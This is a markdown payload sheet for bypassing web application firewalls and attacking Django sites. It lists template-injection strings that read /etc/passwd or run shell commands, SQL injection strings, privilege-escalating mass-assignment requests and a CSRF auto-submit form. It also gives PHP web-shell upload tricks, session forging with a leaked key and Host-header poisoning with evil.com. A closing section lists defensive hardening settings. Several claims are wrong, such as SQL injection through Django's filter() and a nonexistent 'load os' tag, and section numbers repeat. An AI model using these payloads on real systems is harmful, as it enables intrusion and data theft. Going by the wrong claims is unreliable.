---
id: WAF-TECH-006
title: Django WAF Bypass Payloads
category: Technology-Specific Bypasses
target_framework: Django
framework_versions: "3.x - 5.x"
severity_range: Medium-Critical
---

# Django WAF Bypass Payloads

## Framework-Specific Attack Surface

Django characteristics affecting WAF bypass:
- **ORM** - QuerySet injection, raw SQL
- **Template Engine** - Template injection, SSTI
- **Admin Interface** - Default at `/admin/`, mass assignment
- **CSRF Protection** - Token in forms/cookies
- **Session Framework** - Signed cookies, cache backend
- **DRF (Django REST Framework)** - Serializers, viewsets, permissions
- **File Upload** - `MEDIA_ROOT`, `FileField`, `ImageField`
- **Middleware Chain** - Order-dependent processing

---

## 1. Template Injection (SSTI)

### Django Template Language (DTL)
```django
# If user input rendered in template
{{ user_input|safe }}

# Template injection payloads
{{ ''.__class__.__mro__[2].__subclasses__() }}
{{ request.META }}
{{ settings.SECRET_KEY }}
{{ request.user.password }}

# Code execution via template
{% load os %}
{{ os.system('id') }}

# Via template tags
{% include "template.html" with user_input=request.GET.payload %}
```

### Jinja2 (if used instead of DTL)
```jinja2
# More powerful than DTL
{{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}
{{ config.items() }}
{{ request.application.__globals__.__builtins__.open('/etc/passwd').read() }}
{{ ''.__class__.__mro__[1].__subclasses__()[396]('cat /etc/passwd',shell=True,stdout=-1).communicate() }}
```

### Template Injection via Context
```python
# View
def view(request):
    return render(request, 'template.html', {'user_input': request.GET.get('q')})

# Template
{{ user_input|safe }}

# Payload
?q={{ request.META.SECRET_KEY }}
?q={{ settings.DATABASES }}
?q={% debug %}
```

---

## 2. ORM Injection

### QuerySet Injection
```python
# Vulnerable
User.objects.filter(username=request.GET.get('username'))

# Payload
?username=admin' OR '1'='1
?username=admin' UNION SELECT * FROM auth_user--

# Raw SQL injection
User.objects.raw("SELECT * FROM users WHERE name = '%s'" % request.GET.get('name'))

# Payload
?name=admin' OR '1'='1
```

### Django ORM Field Lookups
```python
# If field lookups from user input
User.objects.filter(**request.GET.dict())

# Payload
?username__contains=admin
?username__regex=^admin
?id__gt=0
?password__startswith=
?is_superuser=True

# Nested lookups
?user__profile__is_admin=True
```

### Raw SQL / Extra()
```python
# Extra() with user input
User.objects.extra(where=["username = '%s'" % request.GET.get('username')])

# Payload
?username=admin' OR '1'='1
```

---

## 3. Mass Assignment / Overposting

### ModelForm / Serializer
```python
# Vulnerable - all fields editable
class UserForm(forms.ModelForm):
    class Meta:
        model = User
        fields = '__all__'

# DRF Serializer
class UserSerializer(serializers.ModelSerializer):
    class Meta:
        model = User
        fields = '__all__'

# Payload - modify admin fields
POST /api/users/1/
{
    "username": "attacker",
    "is_superuser": true,
    "is_staff": true,
    "groups": [1],  # Admin group ID
    "user_permissions": [1,2,3]
}
```

### Nested Serializer Mass Assignment
```python
# Nested writable serializer
class UserSerializer(serializers.ModelSerializer):
    profile = ProfileSerializer()
    
    class Meta:
        model = User
        fields = ['username', 'profile']

# Payload
{
    "username": "attacker",
    "profile": {
        "is_verified": true,
        "role": "admin",
        "credit_limit": 999999
    }
}
```

---

## 4. Admin Interface Bypass

### Default Admin URL
```bash
# Default
GET /admin/
GET /admin/login/

# Common alternate paths
GET /administrator/
GET /backend/
GET /manage/
GET /cms/
GET /panel/
```

### Admin Mass Assignment
```bash
# If admin allows mass assignment
POST /admin/auth/user/1/change/
Content-Type: application/x-www-form-urlencoded

username=attacker&is_superuser=on&is_staff=on&groups=1&user_permissions=1,2,3
```

### Admin Inline Injection
```bash
# Inline related objects
POST /admin/app/model/1/change/
inlines-0-field=value&inlines-0-other_field=malicious
```

---

## 5. CSRF Bypass

### Token in Cookie (Default)
```bash
# Django stores CSRF in cookie + form
# If SameSite=None and Secure=False
GET /login/
# Cookie: csrftoken=abc123

# Attacker site
<form action="https://target.com/api/transfer" method="POST">
  <input type="hidden" name="amount" value="1000">
  <input type="hidden" name="to" value="attacker">
</form>
<script>document.forms[0].submit()</script>
```

### CSRF Token in Header
```bash
# If API uses header
POST /api/transfer
X-CSRFToken: <stolen_token>
Content-Type: application/json

{"amount": 1000, "to": "attacker"}
```

### Referer/Origin Check Bypass
```bash
# If only checks Referer
POST /api/action
Referer: https://target.com/
Origin: https://target.com/
```

---

## 6. File Upload Bypass

### ImageField / FileField
```python
# Model
class Document(models.Model):
    file = models.FileField(upload_to='uploads/')

# View
def upload(request):
    Document.objects.create(file=request.FILES['file'])
```

### Bypass Techniques
```bash
# Double extension
filename: shell.php.jpg
Content-Type: image/jpeg
<?php system($_GET['cmd']); ?>

# Null byte (old Django)
filename: shell.php%00.jpg

# MIME type confusion
Content-Type: image/jpeg
# Actual: PHP shell

# Magic bytes
# Prepend JPEG header
\xFF\xD8\xFF\xE0\x00\x10JFIF...
<?php system($_GET['cmd']); ?>

# Path traversal
filename: ../../../var/www/html/shell.php

# Unicode bypass
filename: shell.php\u0000.jpg
filename: shell.php.jpg\u202e.exe

# Case sensitivity
filename: shell.pHp
filename: shell.PHP
```

### Media URL Exposure
```bash
# If MEDIA_URL publicly accessible
GET /media/uploads/shell.php
GET /media/uploads/../../etc/passwd

# Django 4.2+ STORAGES setting
STORAGES = {
    "default": {"BACKEND": "django.core.files.storage.FileSystemStorage"},
    "staticfiles": {"BACKEND": "django.contrib.staticfiles.storage.StaticFilesStorage"}
}
```

---

## 6. REST Framework (DRF) Bypasses

### Bypass Permissions
```python
# If custom permission class has bug
class IsOwner(permissions.BasePermission):
    def has_object_permission(self, request, view, obj):
        return obj.owner == request.user

# Bypass: IDOR
GET /api/users/2/  # Access another user's data
```

### Serializer Validation Bypass
```python
class UserSerializer(serializers.ModelSerializer):
    class Meta:
        model = User
        fields = ['username', 'email']
    
    def validate_email(self, value):
        if User.objects.filter(email=value).exists():
            raise ValidationError("Email exists")

# Bypass: Race condition / case sensitivity
POST /api/users/
{"username": "admin2", "email": "ADMIN@EXAMPLE.COM"}
```

### ViewSet Action Bypass
```python
class UserViewSet(viewsets.ModelViewSet):
    @action(detail=True, methods=['post'])
    def promote(self, request, pk=None):
        user = self.get_object()
        user.is_staff = True
        user.save()

# Bypass: Direct action call
POST /api/users/2/promote/
```

### Nested Router Bypass
```python
# Nested routes
router.register(r'users', UserViewSet)
router.register(r'users/(?P<user_pk>\d+)/posts', PostViewSet)

# Bypass: Access other user's posts
GET /api/users/2/posts/  # Should be /api/users/1/posts/
```

---

## 7. Session / Cache Injection

### Signed Cookie Session
```python
# Default: signed cookie
# settings.py
SESSION_ENGINE = 'django.contrib.sessions.backends.signed_cookies'

# If SECRET_KEY leaked
import itsdangerous
signer = itsdangerous.TimestampSigner(SECRET_KEY)
session_data = {'user_id': 1, 'is_admin': True}
cookie = signer.sign(session_data)
```

### Cache Poisoning
```python
# If cache key uses user input
cache_key = f"user_profile_{request.GET.get('username')}"
cache.set(cache_key, user_data)

# Payload
GET /profile?username=admin;malicious
```

---

## 8. Middleware Bypass

### Middleware Order
```python
# settings.py
MIDDLEWARE = [
    'django.middleware.security.SecurityMiddleware',
    'django.contrib.sessions.middleware.SessionMiddleware',
    'django.middleware.common.CommonMiddleware',
    'django.middleware.csrf.CsrfViewMiddleware',
    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'django.contrib.messages.middleware.MessageMiddleware',
    'django.middleware.clickjacking.XFrameOptionsMiddleware',
]

# Bypass: If custom middleware AFTER auth
# Custom middleware that skips checks
```

### SecurityMiddleware Bypass
```python
# SECURE_SSL_REDIRECT = True
# Bypass: Send HTTP with X-Forwarded-Proto
GET /admin/
X-Forwarded-Proto: https
```

### Host Header Injection
```python
# ALLOWED_HOSTS = ['example.com']
# If not properly validated

GET / HTTP/1.1
Host: evil.com

# Password reset link generated with evil.com
```

---

## 9. Debug / Error Disclosure

### DEBUG = True
```bash
# Trigger 500 error
GET /api/users/invalid_id
POST /api/users/ {invalid_json}
GET /admin/nonexistent/

# Stack trace reveals:
# - SECRET_KEY (sometimes)
# - Database credentials
# - File paths
# - Environment variables
# - SQL queries
# - Settings values
```

### Django Debug Toolbar
```bash
# If installed and DEBUG=True
GET /__debug__/
GET /__debug__/sql/
GET /__debug__/templates/
GET /__debug__/cache/
```

### Sentry / Error Tracking
```bash
# If DSN exposed in frontend
# Check HTML for SENTRY_DSN
```

---

## 9. WAF-Specific Django Bypasses

### Cloudflare
```bash
# Cloudflare may not parse Django-specific paths
GET /admin/login/?next=/admin/
Host: evil.com

# Template injection via Cloudflare cache
GET /page?bio={{request.META.SECRET_KEY}}
```

### ModSecurity (CRS)
```bash
# Rule 941100 (XSS) - test template injection
# Rule 942430 (SQLi) - test ORM injection
# Rule 933160 (RCE) - test template injection

GET /search?q={{7*7}}
GET /search?q={{request.META.SECRET_KEY}}
```

### AWS WAF
```bash
# Test Django-specific patterns
GET /admin/?next=/admin/
Host: evil.com

POST /api/users/
{"is_superuser": true}
```

---

## 10. Verification Checklist

| Test | Payload | Expected Bypass |
|------|---------|-----------------|
| Template Injection | `{{7*7}}` | Code execution |
| SSTI (Jinja2) | `{{config}}` | Config disclosure |
| ORM Injection | `?username=admin'--` | SQLi |
| Mass Assignment | `{"is_superuser": true}` | Privilege escalation |
| Admin Bypass | `/admin/login/?next=/admin/` | Host header poison |
| CSRF | Missing token/referer check | CSRF |
| File Upload | `shell.php.jpg` + PHP content | RCE |
| IDOR | `/api/users/2/` | Data access |
| Debug Mode | Trigger 500 | Info disclosure |
| Host Header | `Host: evil.com` | Password reset poison |

---

## 11. Configuration Hardening (Defense)

```python
# settings.py - Production hardening

# Security
DEBUG = False
SECRET_KEY = env('DJANGO_SECRET_KEY')  # From env, never hardcoded
ALLOWED_HOSTS = ['example.com', 'www.example.com']

# Security Middleware
SECURE_SSL_REDIRECT = True
SECURE_HSTS_SECONDS = 31536000
SECURE_HSTS_INCLUDE_SUBDOMAINS = True
SECURE_HSTS_PRELOAD = True
SECURE_CONTENT_TYPE_NOSNIFF = True
SECURE_BROWSER_XSS_FILTER = True
X_FRAME_OPTIONS = 'DENY'
SECURE_REFERRER_POLICY = 'strict-origin-when-cross-origin'

# Cookies
SESSION_COOKIE_SECURE = True
SESSION_COOKIE_HTTPONLY = True
SESSION_COOKIE_SAMESITE = 'Strict'
CSRF_COOKIE_SECURE = True
CSRF_COOKIE_HTTPONLY = True
CSRF_COOKIE_SAMESITE = 'Strict'
CSRF_TRUSTED_ORIGINS = ['https://example.com']

# Session
SESSION_ENGINE = 'django.contrib.sessions.backends.cache'
SESSION_COOKIE_AGE = 3600  # 1 hour
SESSION_SAVE_EVERY_REQUEST = True

# Host validation
ALLOWED_HOSTS = ['example.com']
SECURE_PROXY_SSL_HEADER = ('HTTP_X_FORWARDED_PROTO', 'https')

# Template security
TEMPLATES = [{
    'BACKEND': 'django.template.backends.django.DjangoTemplates',
    'OPTIONS': {
        'autoescape': True,  # Default True
        'string_if_invalid': '',
    }
}]

# File upload
FILE_UPLOAD_MAX_MEMORY_SIZE = 5242880  # 5MB
DATA_UPLOAD_MAX_MEMORY_SIZE = 5242880
FILE_UPLOAD_PERMISSIONS = 0o640
MEDIA_ROOT = '/var/www/media'  # Outside web root
MEDIA_URL = '/media/'

# Disable admin in production or restrict
# admin.autodiscover()  # Remove or conditionally load

# DRF Security
REST_FRAMEWORK = {
    'DEFAULT_PERMISSION_CLASSES': [
        'rest_framework.permissions.IsAuthenticated',
    ],
    'DEFAULT_AUTHENTICATION_CLASSES': [
        'rest_framework.authentication.SessionAuthentication',
    ],
    'DEFAULT_THROTTLE_CLASSES': [
        'rest_framework.throttling.AnonRateThrottle',
        'rest_framework.throttling.UserRateThrottle'
    ],
    'DEFAULT_THROTTLE_RATES': {
        'anon': '100/day',
        'user': '1000/day'
    },
    'EXCEPTION_HANDLER': 'myapp.utils.custom_exception_handler',
}

# Logging - no sensitive data
LOGGING = {
    'version': 1,
    'disable_existing_loggers': False,
    'filters': {
        'require_debug_false': {
            '()': 'django.utils.log.RequireDebugFalse'
        }
    },
    'handlers': {
        'file': {
            'level': 'WARNING',
            'class': 'logging.FileHandler',
            'filename': '/var/log/django/error.log',
        },
    },
    'loggers': {
        'django': {
            'handlers': ['file'],
            'level': 'WARNING',
            'propagate': True,
        },
    },
}

# Custom middleware for security
# middleware/security.py
class SecurityHeadersMiddleware:
    def __init__(self, get_response):
        self.get_response = get_response
    
    def __call__(self, request):
        response = self.get_response(request)
        response['X-Content-Type-Options'] = 'nosniff'
        response['X-Frame-Options'] = 'DENY'
        response['Referrer-Policy'] = 'strict-origin-when-cross-origin'
        response['Permissions-Policy'] = 'geolocation=(), microphone=()'
        return response

# Model protection
# models.py
class User(AbstractUser):
    class Meta:
        default_permissions = ('view',)  # Remove add/change/delete
    
    def save(self, *args, **kwargs):
        if not self.pk:  # New user
            self.is_superuser = False
            self.is_staff = False
        super().save(*args, **kwargs)

# Admin security
# admin.py
class UserAdmin(admin.ModelAdmin):
    readonly_fields = ('is_superuser', 'is_staff', 'groups', 'user_permissions', 'last_login', 'date_joined')
    list_display = ('username', 'email', 'is_active')
    list_filter = ('is_active',)
    search_fields = ('username', 'email')
    actions = None  # Disable bulk actions
```
